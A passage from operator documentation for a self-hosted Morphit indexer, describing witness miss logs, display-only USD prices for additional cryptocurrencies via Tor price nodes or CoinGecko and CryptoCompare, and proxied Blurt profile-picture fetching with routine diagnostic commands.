  instance never fetches them and shows no "display" link.
- **Logs:** `journalctl -u morphit-indexer | grep witnesses` — `sample_failed` (a
  10-minute sample could not be read; the flag waits for the next),
  `avatar_unavailable` (since v1.23.3 under `account-pictures`: `grep -E
  'witnesses|account-pictures'`; a picture could not be fetched or was not an image; tried
  again after an hour; since v1.23.2 that means both the witness's own host and the
  Blurt image proxy failed, and the reason names both). `… has no DNS records` means the
  picture's host name does not exist in DNS any more — not a fault of your server (on
  2026-11-05 `img.blurt.world` went with the `blurt.world` domain's move to parking
  nameservers, and `images.blurt.buzz` does not exist; most witnesses' pictures were on
  one of the two). Since v1.23.2 those pictures come from the proxy
  (`avatar_via_proxy`).
- **The first hour (v1.23.2).** A fresh install, or the first upgrade to v1.23, shows
  no "missed" flags for an hour: the instance has only just started writing the totals
  down. Then it counts the misses since it started watching, and after 24 hours a full
  day. Upgrades and restarts keep the table; restoring an indexer snapshot empties it
  (it is this instance's own record, never shared), so the hour starts again then. To see it working
  (about 30 rows more every 10 minutes, `first` = when it started):

  ```sh
  sudo -u postgres psql -d morphit_indexer -c "SELECT COUNT(*) AS samples, COUNT(DISTINCT owner) AS witnesses, MIN(sampled_at) AS first, MAX(sampled_at) AS last FROM witness_missed_samples"
  ```

## 56. Prices for the other coins (v1.23.2)

Since v1.23.2 the pay and share-address windows show what an amount of any
coin is worth — "0.0037 ETH (≈11 BRL)" — and fill the amount in for the
order's value. For BLURT, BTC and XMR the prices are the ones your instance
already had. For every coin but BLURT, BTC, XMR and ECX (that is ETH, LTC,
BCH, DASH, DOGE, ZEC, ARRR, DCR, SOL, XRP, HIVE, STEEM, BTS, USDT, USDC and DAI) your indexer now
keeps a USD price too, **for display only**: no fee, check or signature ever
uses it. eCash (ECX) has none: other coins use the same ticker.

What your server asks, on every price refresh (`MORPHIT_INDEXER_PRICE_REFRESH_INTERVAL_MS`):

- **Nothing new over Tor.** The onion Bisq and Haveno price nodes your instance
  already asks for BTC and XMR quote these coins in the same answer; it used to
  throw that part away. (Not HIVE, STEEM and BTS, added in v1.24.0: the
  pricenodes are not known to quote them, so only CoinGecko and CryptoCompare
  price them, and a hidden-only instance shows them without a fiat value.)
- **Where your instance may use clearnet:** one CoinGecko request and one
  CryptoCompare request, each for all of those coins together
  (`MORPHIT_INDEXER_COINGECKO_BASE_URL`, `MORPHIT_INDEXER_CRYPTOCOMPARE_BASE_URL`,
  and their API keys if you set them). A hidden-only instance (no clearnet RPC)
  sends neither.

The answers are combined like the BTC and XMR prices (the median-anchored
robust mean, so one wrong answer is outvoted); a coin without a fresh, plausible
answer is simply not shown. eCash (ECX) is left out on purpose: other coins use
the same ticker, so a provider's "ECX" may not be this eCash. Turning the price
feed off (`MORPHIT_INDEXER_PRICE_FEED_ENABLED=false`) turns this off too.

To see the prices your instance serves — on the instance's server:

```sh
curl -s http://127.0.0.1:8080/v1/listing-fee | jq .asset_prices_usd
```

Users' browsers read them from your own instance, as before; they ask no
price service themselves.

## 57. Profile pictures across the site (v1.23.3)

Since v1.23.3 every page shows an account's picture the same way, in this order:

1. its **Morphit avatar** (set in Settings; on chain, so on every instance) — always, as
   before;
2. its **Blurt profile picture** — only for a visitor who turned pictures on (the
   "display" link on the Blurt Nodes page, or Settings → Profile pictures; off until
   then, remembered in that browser only);
3. the identicon.

What your server does for it, only on a clearnet instance:

- **`GET /v1/avatars/<account>`** fetches the account's Blurt picture exactly as your
  server fetches the witnesses' pictures (§55: the same guarded fetch, the same limits,
  the Blurt image proxy when the picture's own host fails). It answers `404` for an
  account with a Morphit avatar (the page shows that one from the profile) and for one
  with no picture. At most 4 fetches run at once and 64 wait; beyond that, `404` for
  now. The browser still contacts nothing but your site.
- **The picture addresses** come from the chain: the accounts a page asks about within a
  moment are read together (one `get_accounts`), and each answer is kept an hour.
  Pictures are kept a day (48 MiB at most, oldest first out), a failure an hour.
- **Nothing is fetched while nobody looks**, and nothing at all for visitors who left
  pictures off. A visitor's private list of hidden accounts (Settings) never asks.
- **Logs:** `journalctl -u morphit-indexer | grep account-pictures` — `avatar_via_proxy`,
  `avatar_unavailable`, `picture_urls_read_failed` (the chain could not be read; asked
  again next time).

A zero-clearnet (Tor/I2P-only) instance never fetches Blurt pictures: `/v1/instance`
says `"blurt_pictures": false`, and the pages offer no switch. Morphit avatars show there
as everywhere.

